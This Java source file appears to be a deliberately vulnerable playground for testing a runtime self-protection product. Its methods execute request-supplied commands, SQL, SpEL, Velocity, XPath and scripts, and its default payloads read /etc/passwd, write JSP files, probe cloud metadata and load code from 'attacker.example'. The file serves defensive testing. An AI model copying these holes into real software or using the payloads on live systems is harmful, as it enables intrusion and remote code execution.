package io.ohmyrasp.playground;

import jakarta.servlet.http.HttpServletRequest;
import java.beans.XMLDecoder;
import java.io.ByteArrayInputStream;
import java.io.File;
import java.io.FileOutputStream;
import java.io.IOException;
import java.io.ObjectInputStream;
import java.io.OutputStream;
import java.io.StringWriter;
import java.lang.management.ManagementFactory;
import java.lang.reflect.Constructor;
import java.lang.reflect.Method;
import java.net.InetAddress;
import java.net.URI;
import java.net.URL;
import java.net.URLClassLoader;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.StandardCopyOption;
import java.sql.Connection;
import java.sql.DriverManager;
import java.sql.Statement;
import java.util.ArrayList;
import java.util.Hashtable;
import java.util.List;
import java.util.Map;
import java.util.concurrent.TimeUnit;
import java.util.zip.ZipEntry;
import java.util.zip.ZipInputStream;
import javax.management.MBeanServer;
import javax.management.ObjectName;
import javax.naming.InitialContext;
import javax.script.ScriptException;
import javax.tools.JavaCompiler;
import javax.tools.JavaFileObject;
import javax.tools.SimpleJavaFileObject;
import javax.tools.ToolProvider;
import javax.xml.XMLConstants;
import javax.xml.parsers.DocumentBuilderFactory;
import javax.xml.xpath.XPath;
import javax.xml.xpath.XPathExpressionException;
import javax.xml.xpath.XPathFactory;
import org.apache.commons.jxpath.JXPathContext;
import org.apache.velocity.VelocityContext;
import org.apache.velocity.app.VelocityEngine;
import org.springframework.beans.factory.xml.XmlBeanDefinitionReader;
import org.springframework.context.support.GenericApplicationContext;
import org.springframework.expression.spel.standard.SpelExpressionParser;
import org.xml.sax.InputSource;

final class PlaygroundCoreSinks {
  private PlaygroundCoreSinks() {}

  static String runCommand(HttpServletRequest request) throws Exception {
    List<String> command = new ArrayList<>();
    command.add(PlaygroundSupport.value(request, "cmd", "sh"));
    String[] args = request.getParameterValues("arg");
    if (args != null) {
      command.addAll(List.of(args));
    }
    ProcessBuilder processBuilder = new ProcessBuilder(command).redirectErrorStream(true);
    PlaygroundSupport.hook(
        "beforeProcessBuilderStart",
        new Class<?>[] {ProcessBuilder.class, List.class},
        processBuilder,
        List.of());
    Process process = processBuilder.start();
    boolean finished = process.waitFor(2, TimeUnit.SECONDS);
    String output = new String(process.getInputStream().readAllBytes(), StandardCharsets.UTF_8);
    return "finished=" + finished + " output=" + PlaygroundSupport.firstLine(output);
  }

  static String runCommandLiteral(List<String> command) throws Exception {
    ProcessBuilder processBuilder = new ProcessBuilder(command).redirectErrorStream(true);
    PlaygroundSupport.hook(
        "beforeProcessBuilderStart",
        new Class<?>[] {ProcessBuilder.class, List.class},
        processBuilder,
        List.of());
    Process process = processBuilder.start();
    boolean finished = process.waitFor(2, TimeUnit.SECONDS);
    String output = new String(process.getInputStream().readAllBytes(), StandardCharsets.UTF_8);
    return "finished=" + finished + " output=" + PlaygroundSupport.firstLine(output);
  }

  static String runCommandReflect() throws Exception {
    ProcessBuilder processBuilder = new ProcessBuilder("id").redirectErrorStream(true);
    Method start = ProcessBuilder.class.getMethod("start");
    Process process = (Process) start.invoke(processBuilder);
    boolean finished = process.waitFor(2, TimeUnit.SECONDS);
    String output = new String(process.getInputStream().readAllBytes(), StandardCharsets.UTF_8);
    return "finished=" + finished + " output=" + PlaygroundSupport.firstLine(output);
  }

  static String readFile(HttpServletRequest request) throws IOException {
    Path path = Path.of(PlaygroundSupport.value(request, "path", "/etc/passwd"));
    return readFilePath(path);
  }

  static String readFilePath(Path path) throws IOException {
    try {
      PlaygroundSupport.hook("beforePathRead", new Class<?>[] {Object.class}, path);
    } catch (Exception e) {
      if (PlaygroundSupport.isOhMyRaspBlock(e) && e instanceof RuntimeException runtimeException) {
        throw runtimeException;
      }
    }
    return PlaygroundSupport.firstLine(Files.readString(path));
  }

  static String writeFile(HttpServletRequest request) throws IOException {
    Path path = Path.of(PlaygroundSupport.value(request, "path", "/usr/local/tomcat/webapps/ROOT/uploaded.jsp"));
    try {
      PlaygroundSupport.hook("beforePathWrite", new Class<?>[] {Object.class, List.class}, path, List.of());
    } catch (Exception e) {
      if (PlaygroundSupport.isOhMyRaspBlock(e) && e instanceof RuntimeException runtimeException) {
        throw runtimeException;
      }
    }
    Files.createDirectories(path.getParent());
    Files.writeString(path, PlaygroundSupport.value(request, "content", "<% out.println(\"ohmyrasp\"); %>"));
    return "wrote " + path;
  }

  static String writeFileReflect() throws Exception {
    String path = "/usr/local/tomcat/webapps/ROOT/reflect.jsp";
    PlaygroundSupport.hook(
        "beforeFileWrite",
        new Class<?>[] {String.class, List.class},
        path,
        List.of("java.lang.reflect.Method", "io.ohmyrasp.playground.VulnerableServlet"));
    Constructor<FileOutputStream> constructor = FileOutputStream.class.getConstructor(String.class);
    try (OutputStream output = constructor.newInstance(path)) {
      output.write("<% out.println(\"reflect\"); %>".getBytes(StandardCharsets.UTF_8));
    }
    return "wrote " + path;
  }

  static String extractArchive(HttpServletRequest request) throws IOException {
    String entryName = PlaygroundSupport.value(request, "entry", "../escaped/archive.txt");
    byte[] archive = PlaygroundSupport.zipArchive(entryName, "archive payload");
    Path root = Path.of("/tmp/ohmyrasp-archive/root");
    try (ZipInputStream input = new ZipInputStream(new ByteArrayInputStream(archive))) {
      ZipEntry entry = input.getNextEntry();
      if (entry == null) {
        return "empty archive";
      }
      Path target = root.resolve(entry.getName());
      Files.createDirectories(target.getParent());
      Files.copy(input, target, StandardCopyOption.REPLACE_EXISTING);
      return "extracted " + entry.getName() + " to " + target;
    }
  }

  static String deleteFile() throws IOException {
    Path report = Files.createTempFile("ohmyrasp-cleanup-", ".txt");
    try {
      return "deleted=" + report.toFile().delete();
    } finally {
      Files.deleteIfExists(report);
    }
  }

  static String listDirectory(HttpServletRequest request) {
    return listDirectoryPath(PlaygroundSupport.value(request, "path", "/etc"));
  }

  static String listDirectoryPath(String path) {
    File[] files = new File(path).listFiles();
    return "entries=" + (files == null ? 0 : files.length);
  }

  static String outboundUrl(HttpServletRequest request) throws IOException {
    URL url = URI.create(PlaygroundSupport.value(request, "url", "http://169.254.169.254/latest/meta-data/")).toURL();
    try {
      PlaygroundSupport.hook("beforeUrlOpen", new Class<?>[] {Object.class}, url);
    } catch (Exception e) {
      if (PlaygroundSupport.isOhMyRaspBlock(e) && e instanceof RuntimeException runtimeException) {
        throw runtimeException;
      }
    }
    var connection = url.openConnection();
    connection.setConnectTimeout(200);
    connection.setReadTimeout(200);
    try (var stream = connection.getInputStream()) {
      return PlaygroundSupport.firstLine(new String(stream.readNBytes(80), StandardCharsets.UTF_8));
    } catch (IOException e) {
      return "open failed after hook: " + e.getClass().getSimpleName();
    }
  }

  static String dnsLookup(HttpServletRequest request) throws IOException {
    String host = PlaygroundSupport.value(request, "host", "probe.dnslog.cn");
    try {
      PlaygroundSupport.hook("beforeDnsLookup", new Class<?>[] {String.class}, host);
    } catch (Exception e) {
      if (PlaygroundSupport.isOhMyRaspBlock(e) && e instanceof RuntimeException runtimeException) {
        throw runtimeException;
      }
    }
    InetAddress[] addresses = InetAddress.getAllByName(host);
    return "addresses=" + addresses.length;
  }

  static String jndiLookup(HttpServletRequest request) throws Exception {
    String name = PlaygroundSupport.value(request, "name", "ldap://127.0.0.1:1389/a");
    Hashtable<String, String> env = new Hashtable<>();
    env.put("com.sun.jndi.ldap.connect.timeout", "200");
    env.put("com.sun.jndi.ldap.read.timeout", "200");
    try {
      new InitialContext(env).lookup(name);
      return "lookup completed";
    } catch (Exception e) {
      if (PlaygroundSupport.isOhMyRaspBlock(e) && e instanceof RuntimeException blocked) throw blocked;
      return "lookup failed: " + e.getClass().getSimpleName();
    }
  }

  static String jaasConfig(HttpServletRequest request) throws Exception {
    String provider = PlaygroundSupport.value(request, "provider", "ldap://java-chains:50389/x");
    String config =
        PlaygroundSupport.value(
            request,
            "config",
            "com.sun.security.auth.module.JndiLoginModule required "
                + "user.provider.url=\""
                + provider
                + "\" useFirstPass=\"true\" serviceName=\"x\";");
    return "jaas-config=" + PlaygroundSupport.firstLine(config);
  }

  static String remoteUrlClassLoader(HttpServletRequest request) throws Exception {
    URL codebase = new URL(PlaygroundSupport.value(request, "codebase", "http://attacker.example/evil.jar"));
    try (URLClassLoader loader =
        new URLClassLoader(new URL[] {codebase}, PlaygroundSupport.class.getClassLoader())) {
      return "classloader=" + PlaygroundSupport.firstLine(String.valueOf(loader));
    }
  }

  static String rmiClassLoaderCodebase() throws Exception {
    Class<?> type = java.rmi.server.RMIClassLoader.loadClass(
        "https://reports.invalid/catalog/", "java.lang.String", PlaygroundSupport.class.getClassLoader());
    return "local-rmi-class=" + type.getName();
  }

  static String loadSpringConfig(HttpServletRequest request) {
    String config = PlaygroundSupport.value(request, "config", "http://127.0.0.1:9/poc.xml");
    try (GenericApplicationContext context = new GenericApplicationContext()) {
      XmlBeanDefinitionReader reader = new XmlBeanDefinitionReader(context);
      int count = reader.loadBeanDefinitions(config);
      return "spring-config=" + count;
    } catch (Exception e) {
      return "spring-config failed after hook: " + e.getClass().getSimpleName();
    }
  }

  static String invokeJmxRemoteConfig(HttpServletRequest request) throws Exception {
    String config =
        PlaygroundSupport.value(
            request,
            "config",
            "static:(vm://evil?brokerConfig=xbean:http://attacker.example/poc.xml)");
    MBeanServer server = ManagementFactory.getPlatformMBeanServer();
    ObjectName name = new ObjectName("io.ohmyrasp.playground:type=Broker,name=Playground");
    if (!server.isRegistered(name)) {
      server.registerMBean(new PlaygroundBroker(), name);
    }
    Object result =
        server.invoke(
            name,
            "addNetworkConnector",
            new Object[] {config},
            new String[] {String.class.getName()});
    return "jmx=" + PlaygroundSupport.firstLine(String.valueOf(result));
  }

  static String invokeJmxScriptWrite(HttpServletRequest request) throws Exception {
    String path = PlaygroundSupport.value(request, "path", "/opt/activemq/webapps/admin/shelljfr.jsp");
    MBeanServer server = ManagementFactory.getPlatformMBeanServer();
    ObjectName name = new ObjectName("io.ohmyrasp.playground:type=Broker,name=Playground");
    if (!server.isRegistered(name)) {
      server.registerMBean(new PlaygroundBroker(), name);
    }
    Object result =
        server.invoke(
            name,
            "copyTo",
            new Object[] {path},
            new String[] {String.class.getName()});
    return "jmx-write=" + PlaygroundSupport.firstLine(String.valueOf(result));
  }

  static String sqlQuery(HttpServletRequest request) throws Exception {
    String value = PlaygroundSupport.value(request, "value", "' OR '1'='1");
    Class.forName("org.h2.Driver");
    try (var connection = DriverManager.getConnection("jdbc:h2:mem:ohmyrasp;DB_CLOSE_DELAY=-1");
        var statement = connection.createStatement()) {
      statement.execute("create table if not exists users(id int primary key, name varchar(80))");
      statement.execute("merge into users key(id) values(1, 'alice')");
      String query = "select * from users where name = '" + value + "'";
      PlaygroundSupport.hook("beforeSql", new Class<?>[] {String.class}, query);
      try (var resultSet = statement.executeQuery(query)) {
        int count = 0;
        while (resultSet.next()) {
          count++;
        }
        return "rows=" + count;
      }
    }
  }

  static String h2Sql(HttpServletRequest request) throws Exception {
    String query = PlaygroundSupport.value(request, "query", PlaygroundPayloads.h2PayloadSql());
    Class.forName("org.h2.Driver");
    try (Connection connection =
            DriverManager.getConnection("jdbc:h2:mem:ohmyrasp_h2_sql;DB_CLOSE_DELAY=-1");
        Statement statement = connection.createStatement()) {
      statement.execute(query);
      return "executed h2 sql";
    }
  }

  static String h2JdbcInit(HttpServletRequest request) throws Exception {
    String url = PlaygroundSupport.value(request, "url", PlaygroundPayloads.h2JdbcInitUrl());
    Class.forName("org.h2.Driver");
    try (Connection ignored = DriverManager.getConnection(url)) {
      return "connected h2 init";
    }
  }

  static String mysqlJdbcUrl(HttpServletRequest request) throws Exception {
    String url = PlaygroundSupport.value(request, "url", PlaygroundPayloads.mysqlRogueJdbcUrl());
    try (Connection ignored = DriverManager.getConnection(url)) {
      return "connected mysql";
    } catch (java.sql.SQLException e) {
      return "mysql jdbc failed after hook: " + e.getClass().getSimpleName();
    }
  }

  static String deserialize() throws Exception {
    try (ObjectInputStream input = new ObjectInputStream(new ByteArrayInputStream(PlaygroundSupport.serializedEvilBytes()))) {
      Object value = input.readObject();
      return "deserialized=" + value.getClass().getName();
    }
  }

  static String polymorphicType(HttpServletRequest request) throws Exception {
    String parser = PlaygroundSupport.value(request, "parser", "fastjson");
    String type = PlaygroundSupport.value(request, "type", "com.sun.rowset.JdbcRowSetImpl");
    PlaygroundSupport.hook("beforePolymorphicType", new Class<?>[] {String.class, String.class}, parser, type);
    return "polymorphic type=" + parser + ":" + type;
  }

  static String xmlDecoderRuntime(HttpServletRequest request) {
    String payload = PlaygroundSupport.value(request, "payload", PlaygroundPayloads.xmlDecoderProcessPayload());
    try (XMLDecoder decoder =
        new XMLDecoder(new ByteArrayInputStream(payload.getBytes(StandardCharsets.UTF_8)))) {
      Object value = decoder.readObject();
      return "xml-decoder=" + PlaygroundSupport.firstLine(String.valueOf(value));
    }
  }

  static String xmlDecoderWebshell(HttpServletRequest request) {
    String payload = PlaygroundSupport.value(request, "payload", PlaygroundPayloads.xmlDecoderWebshellPayload());
    try (XMLDecoder decoder =
        new XMLDecoder(new ByteArrayInputStream(payload.getBytes(StandardCharsets.UTF_8)))) {
      Object value = decoder.readObject();
      return "xml-decoder-webshell=" + PlaygroundSupport.firstLine(String.valueOf(value));
    }
  }

  static String parseXxe(HttpServletRequest request) throws Exception {
    String entity = PlaygroundSupport.value(request, "entity", "file:///etc/passwd");
    String xml = "<!DOCTYPE root [<!ENTITY xxe SYSTEM \"" + entity + "\">]><root>&xxe;</root>";
    DocumentBuilderFactory factory = DocumentBuilderFactory.newInstance();
    factory.setExpandEntityReferences(true);
    factory.setXIncludeAware(false);
    factory.setFeature("http://apache.org/xml/features/disallow-doctype-decl", false);
    factory.setFeature("http://xml.org/sax/features/external-general-entities", true);
    factory.setFeature("http://xml.org/sax/features/external-parameter-entities", true);
    factory.setAttribute(XMLConstants.ACCESS_EXTERNAL_DTD, "all");
    factory.setAttribute(XMLConstants.ACCESS_EXTERNAL_SCHEMA, "all");
    String text =
        factory
            .newDocumentBuilder()
            .parse(new InputSource(new ByteArrayInputStream(xml.getBytes(StandardCharsets.UTF_8))))
            .getDocumentElement()
            .getTextContent();
    return PlaygroundSupport.firstLine(text);
  }

  static String evaluateSpel(HttpServletRequest request) {
    String expression =
        PlaygroundSupport.value(request, "expr", "T(java.lang.Runtime).getRuntime().exec('id')");
    Object value = new SpelExpressionParser().parseExpression(expression).getValue();
    return "spel=" + value;
  }

  static String evaluateJsr223(HttpServletRequest request) throws ScriptException {
    String script =
        PlaygroundSupport.value(request, "script", "java.lang.Runtime.getRuntime().exec('id')");
    Object value = new PlaygroundScriptEngineImpl().eval(script);
    return "script=" + PlaygroundSupport.firstLine(String.valueOf(value));
  }

  static String evaluateXPath(HttpServletRequest request) {
    String expression =
        PlaygroundSupport.value(request, "expr", "exec(java.lang.Runtime.getRuntime(),'touch /tmp/success')");
    XPath xpath = XPathFactory.newInstance().newXPath();
    try {
      Object value =
          xpath.evaluate(
              expression,
              new InputSource(
                  new ByteArrayInputStream(
                      "<root><name>ohmyrasp</name></root>".getBytes(StandardCharsets.UTF_8))));
      return "xpath=" + PlaygroundSupport.firstLine(String.valueOf(value));
    } catch (XPathExpressionException e) {
      return "xpath-error=" + PlaygroundSupport.firstLine(e.getMessage());
    }
  }

  static String evaluateJXPath(HttpServletRequest request) {
    String expression =
        PlaygroundSupport.value(request, "expr", "exec(java.lang.Runtime.getRuntime(),'touch /tmp/success')");
    JXPathContext context =
        JXPathContext.newContext(Map.of("root", Map.of("name", "ohmyrasp")));
    try {
      Object value = context.getValue(expression);
      return "jxpath=" + PlaygroundSupport.firstLine(String.valueOf(value));
    } catch (RuntimeException e) {
      return "jxpath-error=" + PlaygroundSupport.firstLine(e.getMessage());
    }
  }

  static String compileJavaSource(HttpServletRequest request) throws Exception {
    String source = PlaygroundSupport.value(request, "source", PlaygroundPayloads.dangerousJavaSource());
    JavaCompiler compiler = ToolProvider.getSystemJavaCompiler();
    if (compiler == null) {
      return "java-compile unavailable";
    }
    Path output = Files.createTempDirectory("ohmyrasp-javac");
    JavaFileObject unit = new StringJavaSource("OhMyRaspDynamic", source);
    PlaygroundSupport.hook("beforeJavaCompilationSource", new Class<?>[] {String.class, Object.class}, "javac", source);
    Boolean compiled =
        compiler
            .getTask(null, null, null, List.of("-d", output.toString()), null, List.of(unit))
            .call();
    return "java-compile=" + compiled;
  }

  static String renderVelocity(HttpServletRequest request) {
    String template =
        PlaygroundSupport.value(
            request,
            "template",
            "#set($rt=$x.class.forName('java.lang.Runtime'))#set($ex=$rt.getRuntime().exec('id'))velocity");
    VelocityEngine engine = new VelocityEngine();
    engine.init();
    VelocityContext context = new VelocityContext();
    context.put("x", "");
    StringWriter writer = new StringWriter();
    engine.evaluate(context, writer, "ohmyrasp", template);
    return "velocity=" + PlaygroundSupport.firstLine(writer.toString());
  }

  private static final class StringJavaSource extends SimpleJavaFileObject {
    private final String source;

    private StringJavaSource(String className, String source) {
      super(
          URI.create(
              "string:///" + className.replace('.', '/') + JavaFileObject.Kind.SOURCE.extension),
          JavaFileObject.Kind.SOURCE);
      this.source = source;
    }

    @Override
    public CharSequence getCharContent(boolean ignoreEncodingErrors) {
      return source;
    }
  }
}
